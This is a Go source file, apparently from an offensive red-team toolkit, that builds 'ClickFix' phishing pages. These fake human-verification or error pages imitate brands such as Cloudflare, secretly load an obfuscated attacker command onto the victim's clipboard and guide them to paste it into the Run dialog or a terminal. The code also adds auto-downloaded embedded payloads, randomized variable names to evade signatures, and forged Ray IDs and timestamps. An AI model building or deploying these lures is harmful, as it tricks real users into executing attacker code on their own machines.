// Package webweapon builds self-contained HTML initial-access lures in pure Go:
//
//   - ClickFix (T1204.004 User Execution: Malicious Copy and Paste): a fake
//     "verify you are human" / "fix this error" page that primes the clipboard
//     with an operator command and walks the victim through pasting it into the
//     Run dialog (Win+R) / Terminal. No download, no macro — the user runs it
//     themselves, sidestepping file-based controls.
//
// HTML smuggling used to live here too. It was REMOVED rather than kept: the RaccDrop
// tool page (static/raccdrop.html, served at /tools/raccdrop) is a strict superset —
// the same Blob/base64 client-side reassembly, but with AES on top of rolling XOR and
// chunked embedding — so this was the weaker of two implementations of T1027.006. The
// ATT&CK token moved with the capability (pkg/attack: htmlsmuggle → raccdrop) so the
// matrix still reports the technique against the thing that actually ships it.
//
// Every generator here emits one standalone .html document (no external resources).
// Operator strings are JSON-encoded before being embedded as JS literals, so quoting
// is safe regardless of the command/filename content.
package webweapon

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"html"
	"math/rand"
	"strings"
)

// ── ClickFix ────────────────────────────────────────────────────────────────

// ClickFixOptions configures a copy-and-paste lure page.
//
// Every presentation field is OPTIONAL and falls back to the selected brand
// theme's default (see brands.go). That is what makes the WYSIWYG designer work:
// the operator edits one field and only that field changes.
type ClickFixOptions struct {
	Command string // the command primed into the clipboard (required)
	OS      string // windows | macos | linux — selects the paste-and-run steps

	// Lang selects the page language: "" (English — the 1:1 default), a code such
	// as "de" (that language, fixed, one language in the document), or "auto"
	// (English markup plus a script that follows navigator.languages). See i18n.go.
	Lang string

	// Brand selects the visual theme ("generic" when empty).
	Brand Brand
	// Obfuscate transforms the clipboard command (see obfuscate.go). Empty == none.
	Obfuscate Obfuscation
	// Seed makes the obfuscation reproducible; two builds with different seeds of
	// the same command differ where a method has freedom.
	Seed int64

	// Presentation overrides (empty = theme default).
	Title       string
	Heading     string
	Note        string
	CheckLabel  string
	ButtonLabel string
	Footer      string
	Accent      string
	Surface     string
	Background  string
	CmdBg       string // colour of the decoy-token box
	CmdText     string // text colour inside it

	// ThemeMode selects the colour scheme: "" (the brand's native one — the 1:1
	// default), "light", "dark", or "auto" (native as the base, the other scheme
	// applied under the victim's prefers-color-scheme).
	ThemeMode string

	// LogoImage replaces the brand mark with an operator-supplied image, embedded
	// as a data URI so the page stays a single self-contained file. LogoImageName
	// is only used for the error text. See logoMarkup for the handling rules —
	// notably that the image is always rendered through <img>, never inlined as
	// markup, so an SVG upload cannot execute script in the lure page.
	LogoImage     []byte
	LogoImageName string

	// Decoy is the harmless text shown in the token box while the real command
	// sits on the clipboard. Empty generates a plausible verification id.
	Decoy string
	// Redirect is the URL the confirm button navigates to (theme default if empty,
	// none if the theme has none).
	Redirect string

	// EmbedPayload is an optional binary auto-downloaded on verify, and EmbedName
	// the filename it is saved as. The bytes are base64'd into the page, so the
	// document grows by ~4/3 of the payload — see ClickFixRestGaps.
	EmbedPayload []byte
	EmbedName    string

	// Preview renders the page with every side effect DISABLED (no clipboard
	// write, no download, no redirect) plus a banner saying so. Used by the
	// designer, which renders this in the operator's own browser — a preview that
	// wrote to the clipboard would hand the operator's next paste a live payload.
	Preview bool
}

// ClickFixTechniques / ClickFixRestGaps mirror the xlsxweapon honesty surface.
func ClickFixTechniques() []string { return []string{"T1204.004", "T1059.001", "T1566.002"} }

func ClickFixRestGaps() []string {
	return []string{
		"Requires the victim to actively paste and run the command — social engineering, not an exploit. No code runs from the page itself.",
		"navigator.clipboard.writeText needs a user gesture and a secure context (https:// or localhost); on plain http the page falls back to showing the real command in a textarea the victim must copy manually — which also means the decoy is NOT shown there.",
		"The pasted command still executes in the user's own context with normal logging/AMSI/EDR visibility — ClickFix hides the delivery, not the execution. PowerShell Script Block Logging (4104) records the DECODED script whatever obfuscation was used.",
		"Modern browsers may warn on clipboard writes; some managed environments disable the Run dialog (Win+R) via policy, and Windows 11 24H2+ surfaces clipboard access more prominently.",
		"The brand themes are STYLE APPROXIMATIONS built from CSS and primitive SVG shapes — no brand logo or font is embedded (a licensing problem, and a byte-identical logo is a trivial static IOC). They resemble; they are not pixel-perfect clones.",
		"An embedded payload inflates the page by ~4/3 of its size and is the one part of the lure that is a file on the wire — a large base64 blob in an HTML document is itself detectable, and the download still gets MOTW.",
		"Preview mode disables the clipboard write, the auto-download and the redirect. It is a rendering of the page, NOT a test of whether the clipboard path works in the victim's browser — that depends on their origin being a secure context.",
	}
}

// ClickFix builds the lure HTML.
func ClickFix(o ClickFixOptions) ([]byte, error) {
	if strings.TrimSpace(o.Command) == "" {
		return nil, errors.New("no command to prime the clipboard with")
	}
	if o.EmbedName == "" && len(o.EmbedPayload) > 0 {
		return nil, errors.New("an embedded payload needs a filename to save it as")
	}

	loc := LocaleFor(o.Lang)
	auto := normLang(o.Lang) == langAuto
	// localise first, merge second: an operator override must win in every language.
	theme := ThemeFor(o.Brand).localise(loc).merge(o)
	pal, darkBlock := theme.resolve(o.ThemeMode)

	langJS, err := l10nJS(o)
	if err != nil {
		return nil, err
	}

	logo, err := logoMarkup(o, theme)
	if err != nil {
		return nil, err
	}
	cmd := Obfuscate(o.Command, o.Obfuscate, o.Seed)
	decoy := firstNonEmpty(o.Decoy, defaultDecoy(cmd, o.Seed))

	js, err := clickFixJS(o, cmd, decoy, theme, loc)
	if err != nil {
		return nil, err
	}

	banner := ""
	if o.Preview {
		// The layouts all carry a #pvbanner anchor; it stays empty in a live build.
		banner = `<div id="pvbanner"></div>`
	}

	page, err := render(theme.Layout, map[string]string{
		"lang":        loc.Code,
		"title":       html.EscapeString(theme.Title),
		"font":        theme.Font,
		"mono":        theme.Mono,
		"logo":        logo,
		"brand":       html.EscapeString(theme.BrandName),
		"accent":      theme.Accent,
		"accent_dark": theme.AccentDark,
		"bg":          pal.Bg,
		"card":        pal.Surface,
		"border":      pal.Border,
		"text":        pal.Text,
		"sub":         pal.Muted,
		"cmd_bg":      pal.CmdBg,
		"cmd_text":    pal.CmdText,
		"dark_block":  darkBlock,
		// The four localisable blocks are wrapped with a data-l10n hook in auto mode
		// only, so a fixed-language document carries no localisation scaffolding.
		"heading": wrapL10n("heading", html.EscapeString(theme.Heading), auto),
		// Note and footer carry theme-authored markup (<br>, <a>), so they are not
		// escaped. An OPERATOR-supplied note is escaped before it gets here.
		"subtext":     wrapL10n("subtext", theme.Note, auto),
		"steps":       wrapL10n("steps", stepsHTML(o.OS, theme.StepStyle, loc), auto),
		"decoy":       html.EscapeString(decoy),
		"button":      html.EscapeString(theme.Button),
		"footer":      wrapL10n("footer", theme.FooterText, auto),
		"copied":      html.EscapeString(badgeText(theme, loc)),
		"l10n_js":     langJS,
		"status_msgs": jsStringSlice(theme.StatusMsgs),
		"js":          js,
		"banner":      banner,
		// Per-brand extras. Cloudflare's layout prints a Ray ID line; a real Ray ID
		// is 16 hex characters, NOT the verification token, so it gets its own
		// value — reusing the decoy there was a tell.
		"ray_id":    rayID(cmd, o.Seed),
		"timestamp": buildStamp(o.Seed),
	})
	if err != nil {
		return nil, err
	}
	return []byte(page), nil
}

// clickFixJS assembles the behaviour block: the load-time clipboard write, the
// chunked payload drop, the progress handler — and, in preview mode only, the
// banner.
func clickFixJS(o ClickFixOptions, cmd, decoy string, theme Theme, loc Locale) (string, error) {
	r := rand.New(rand.NewSource(o.Seed)) //nolint:gosec // per-build variety, not secrecy
	name := func() string { return jsIdent(r) }

	chunks := `""`
	if len(o.EmbedPayload) > 0 {
		chunks = chunkedB64(o.EmbedPayload, payloadChunk)
	}
	banner := ""
	if o.Preview {
		banner = clickFixBannerJS
	}
	return render(clickFixBehaviour, map[string]string{
		"cmd":            jsString(cmd),
		"decoy":          jsString(decoy),
		"redirect":       jsString(theme.Redirect),
		"preview":        boolJS(o.Preview),
		"payload_chunks": chunks,
		"payload_name":   jsString(o.EmbedName),
		"v_text":         name(),
		"v_clip":         name(),
		"v_b64":          name(),
		"v_bytes":        name(),
		"v_blob":         name(),
		"v_url":          name(),
		"v_a":            name(),
		"t_verifying":    jsString(loc.Verifying),
		"t_verified":     jsString(loc.Verified),
		"banner_js":      banner,
	})
}

// payloadChunk is the base64 chunk size, kept at the original's 8000 so a
// multi-megabyte payload is not one single string literal.
const payloadChunk = 8000

// chunkedB64 renders data as a JS array of base64 chunks for .join(”).
func chunkedB64(data []byte, n int) string {
	b64 := base64.StdEncoding.EncodeToString(data)
	var parts []string
	for i := 0; i < len(b64); i += n {
		end := i + n
		if end > len(b64) {
			end = len(b64)
		}
		parts = append(parts, jsString(b64[i:end]))
	}
	return strings.Join(parts, ",\n    ")
}

// jsIdent returns an 8-character lowercase identifier — the original's per-build
// variable-name polymorphism.
func jsIdent(r *rand.Rand) string {
	b := make([]byte, 8)
	for i := range b {
		b[i] = byte('a' + r.Intn(26))
	}
	return string(b)
}

// jsStringSlice renders a []string as a JS array literal.
func jsStringSlice(in []string) string {
	parts := make([]string, 0, len(in))
	for _, s := range in {
		parts = append(parts, jsString(s))
	}
	return "[" + strings.Join(parts, ",") + "]"
}

// ClickFixCommand returns the exact string the page will place on the clipboard,
// so the designer can show it without rendering the whole document.
func ClickFixCommand(o ClickFixOptions) string {
	return Obfuscate(o.Command, o.Obfuscate, o.Seed)
}

// defaultDecoy derives a harmless-looking verification id. Shape follows the
// original (verify-<6>-<8>-<6>, lowercase alphanumeric); derived from the command
// and the seed rather than crypto/rand so a build is reproducible.
func defaultDecoy(cmd string, seed int64) string {
	h := sha256Sumappend(nil, cmd, seed)
	const alpha = "abcdefghijklmnopqrstuvwxyz0123456789"
	out := make([]byte, 0, 24)
	out = append(out, "verify-"...)
	for i, n := range []int{6, 8, 6} {
		if i > 0 {
			out = append(out, '-')
		}
		for j := 0; j < n; j++ {
			out = append(out, alpha[int(h[(i*8+j)%len(h)])%len(alpha)])
		}
	}
	return string(out)
}

// sha256Sumappend hashes the command together with the seed.
func sha256Sumappend(_ []byte, cmd string, seed int64) [32]byte {
	return sha256.Sum256([]byte(fmt.Sprintf("%s|%d", cmd, seed)))
}

// ── helpers ──────────────────────────────────────────────────────────────

func firstNonEmpty(vs ...string) string {
	for _, v := range vs {
		if strings.TrimSpace(v) != "" {
			return v
		}
	}
	return ""
}

// jsString safely renders a Go string as a JS string literal (JSON-encoded).
func jsString(s string) string {
	b, err := json.Marshal(s)
	if err != nil {
		return "\"\""
	}
	return string(b)
}

func boolJS(b bool) string {
	if b {
		return "true"
	}
	return "false"
}

// rayID derives a plausible 16-hex-character edge request id. Derived from the
// command and seed rather than crypto/rand so a build stays reproducible.
func rayID(cmd string, seed int64) string {
	h := sha256.Sum256([]byte(fmt.Sprintf("ray|%s|%d", cmd, seed)))
	return hex.EncodeToString(h[:8])
}

// buildStamp renders the UTC date shown next to the Ray ID. Derived from the seed,
// not time.Now(): a lure built today and delivered next week should not carry a
// timestamp that contradicts itself, and a fixed value keeps builds reproducible.
func buildStamp(seed int64) string {
	h := sha256.Sum256([]byte(fmt.Sprintf("stamp|%d", seed)))
	// A plausible recent UTC time, stable per seed.
	hour := int(h[0]) % 24
	minute := int(h[1]) % 60
	return fmt.Sprintf("%02d:%02d UTC", hour, minute)
}
